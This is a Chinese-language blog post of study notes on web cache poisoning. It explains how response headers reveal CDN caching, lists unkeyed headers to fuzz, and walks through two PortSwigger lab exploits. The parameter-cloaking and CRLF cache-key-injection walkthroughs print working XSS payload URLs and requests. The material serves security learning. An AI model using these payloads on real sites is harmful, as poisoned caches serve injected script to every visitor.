---
title: "Web 缓存中毒漏洞学习"
description: "Web 缓存中毒与缓存欺骗漏洞学习笔记：CDN 缓存判断、缓存键与常见利用方式。"
pubDatetime: 2026-03-02T00:00:00+08:00
tags:
  - Web缓存
  - CDN
  - 漏洞挖掘
draft: false
hideEditPost: true
---

## web缓存中毒漏洞学习



```c++
理解cdn与缓存
    https://blog.51cto.com/u_12004792/3140612
漏洞利用学习
    https://portswigger.net/web-security/web-cache-deception
```



```c++
当发送一个http请求时可以根据响应头判断目标网站是否使用了cdn缓存吗
    
可以根据响应头判断目标网站是否使用了 CDN 缓存。常见的判断依据有：查看X-Cache、X-Cache-Status等字段，如果值为HIT，则很可能使用了 CDN 缓存；还有Server字段，若显示为知名 CDN 服务商的名称，也能侧面说明使用了 CDN。另外，Age字段能反映缓存时间，存在该字段且有值也暗示使用了 CDN 缓存。你若想了解更多关于 HTTP 响应头或 CDN 的细节，比如某些特定 CDN 的响应头特征，都能随时问我。
    
    是否可以根据响应头判断当前请求是缓存还是真实服务器的响应
    
可以通过分析 HTTP 响应头中的一些字段，来判断当前请求的响应是来自缓存还是真实服务器 ，以下为你介绍常见的判断依据：
1. Cache - Control 字段
no - cache：表明资源不能被缓存，每次请求都需要从源服务器获取最新内容，所以响应必然来自真实服务器。例如：Cache - Control: no - cache ，这种情况下响应不是来自缓存。
max - age： 若设置了一个较大的数值（如 Cache - Control: max - age = 3600 ，表示该资源在接下来的 3600 秒内有效），并且在这个时间范围内再次请求该资源，很可能得到的是缓存的响应。若超过这个时间，下一次请求就可能从真实服务器获取。
2. Expires 字段
该字段是一个具体的日期和时间，代表资源的过期时间。如果当前时间在过期时间之前，并且缓存设置允许，响应可能来自缓存。例如，Expires: Thu, 01 Dec 2022 16:00:00 GMT ，若当前时间在此之前，且满足其他缓存条件，响应可能是缓存的。
3. X - Cache 字段
许多 CDN 和代理服务器会添加这个自定义字段。如果值为 HIT ，意味着请求的资源是从缓存中获取的；如果是 MISS ，则表示缓存中没有该资源，响应来自真实服务器。例如，X - Cache: HIT ，表明响应来自缓存。
4. Age 字段
此响应头表示从原始服务器生成响应到客户端接收到响应所经过的时间（以秒为单位）。如果存在 Age 字段且值大于 0，说明响应是从缓存中获取的，因为这个时间记录了响应在缓存中停留的时长。例如，Age: 120 ，表示该响应已在缓存中存在了 120 秒。

```

https://mp.weixin.qq.com/s/pvyIt1X64oQkuHgYQ65yaA



缓存投毒相关漏洞可以关注一下



![image-20250702111059010](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250702111059010.png?imageMogr2/format/webp)



比如这种通过修改header头，参数，某个界面一直读取异常的缓存返回值这样。

有vary cache 这样



在发布文章后不久，我发现在 Cloudflare 也存在相同的大写 HOST 头缓存攻击漏洞，并且并不需要自定义配置。这意味着 Cloudflare 在将 HOST 头引入缓存键之前会将其转换为小写，但始终按客户端发送的形式转发。如果任何位于 Cloudflare 后的后端在收到大写 HOST 头时返回不同的响应，这将导致缓存被污染。

```verilog
host 头 content-type
```



![image-20250702111449179](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250702111449179.png?imageMogr2/format/webp)

```verilog
 x-http-method-override: HEAD 
X-Forwarded-Scheme
```

**header 头fuzz功能**   !!!!!!!!!!!!!!!!!!!!

![image-20250702112035811](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250702112035811.png?imageMogr2/format/webp)

![image-20250702112412069](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250702112412069.png?imageMogr2/format/webp)



```verilog
x-forwarded-scheme
\
x-forwarded-host
capitalized host header
x-forwarded-proto
x-http-method-override
x-amz-website-redirect-location
authorization
x-rewrite-url
x-host
user-agent
handle
x-original-url
x-original-host
x-forwarded-prefix
x-amz-server-side-encryption
trailer
fastly-ssl
fastly-host
fastly-ff
fastly-client-ip
content-type
api-version
acunetix-header
accept-version 
```





[Lab: Web cache poisoning with an unkeyed header | Web Security Academy](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-header)



![image-20250123200532616](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250123200532616.png?imageMogr2/format/webp)



```c++
Cache-Control: max-age=30 缓存服务器最大缓存源站时间
Age: 12  当前界面停留在缓存服务器时间
```



[PortSwigger/param-miner](https://github.com/PortSwigger/param-miner)

[How to use Param Miner to detect fat GET cache poisoning - YouTube](https://www.youtube.com/watch?v=TQ42N8fqxw4)

[Using Param Miner to Discover Parameters in Burp Suite](https://www.youtube.com/watch?v=-_sVJgKWAME)

[Ryan Armstrong - YouTube](https://www.youtube.com/@Ryan_Armstrong)



参数搜索

param miner插件

自动fuzz header头 get post json参数数据

记录比较有意思的判断缓存

[实验室：参数隐藏 |网络安全学院](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-param-cloaking)

这里先fuzz判断除了一个非缓存键参数

```c++
utm_content
```

然后利用cdn与源站服务器解析差异进行漏洞利用



```c++
?callback=setCountryCookie&utm_content=xxx;callback=alert(1234)
```

cdn解析是两个参数

```c++
callback=setCountryCookie
utm_content=xxx;callback=alert(1234)
```



并且这里只有callback是缓存键，utm_content是fuzz出来的非缓存键

源站ruby会解析分号

```c++
最终是三个参数并且把callback值解析为alert（123）
```

最终把路由/?callback=setCountryCookie

给缓存投毒了。



```c++
利用总结
    host端口缓存
    查询字符缓存
    非缓存键键入投毒界面
    get方式body部分传参或者X-HTTP-Method-Override: POST，进行缓存键投毒
    非缓存键毒害js css
    浏览器url编码绕过缓存投毒（较为鸡肋）
```

[Lab: Cache key injection | Web Security Academy](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection)

这个技巧性比较高一些记录一下，虽然实战利用较为苛刻。



首先梳理访问逻辑

```c++
访问
    https://0a1800c7046c2c1a81bc3ea6001e0051.web-security-academy.net/
302
    Location: /login?lang=en
访问
/login?lang=en
跳转
Location: /login/?lang=en
    访问
    https://0a1800c7046c2c1a81bc3ea6001e0051.web-security-academy.net/login/?lang=en
页面加载了一个如下js请求
    

```

![image-20250124181548567](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250124181548567.png?imageMogr2/format/webp)



注意其中

```c++
Vary: origin
```

表名当前origin参数一定是一个缓存键，输入试试

![image-20250124181622767](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20250124181622767.png?imageMogr2/format/webp)

不同的origin值都是miss 说明Origin是一个缓存键

根据返回包尝试xss

实体编码无果，将cors参数值改为1，（实战中根据参数名推测功能点）

```c++
GET /js/localize.js?lang=en?utm_content=z&cors=1&x=1 HTTP/2
Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$

缓存key为
    
/js/localize.js?lang=en?cors=1&x=1$$origin=x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(0)$$$$
```

这里用了crlf让js界面反弹xss

这里的$$$$是因为配合后面的缓存key

访问请求

```c++
访问请求
/login?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23

因为cdn不会解析?utm_content=

    此时缓存key为/login?lang=en$$ 相当于把/login?lang=en界面劫持到了(这里的$$是分割请求header参数)
    
    Location: /login/?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23
   
    
       之后访问/login/?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23
         会触发访问请求
```

​            

```c++
/js/localize.js?lang=en?utm_content=x&cors=1&x=1$$origin=x%0d%0aContent-Length: 8%0d%0a%0d%0aalert(1)$$#&cors=0
    
    这里的#号把cors参数配置为1，因为此时这个访问最终的缓存键触发的是url加上$$符，一共是4个$$刚好触发前面的缓存键的js
    
```

666





![image-20261205223211029](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20261205223211029.png?imageMogr2/format/webp)
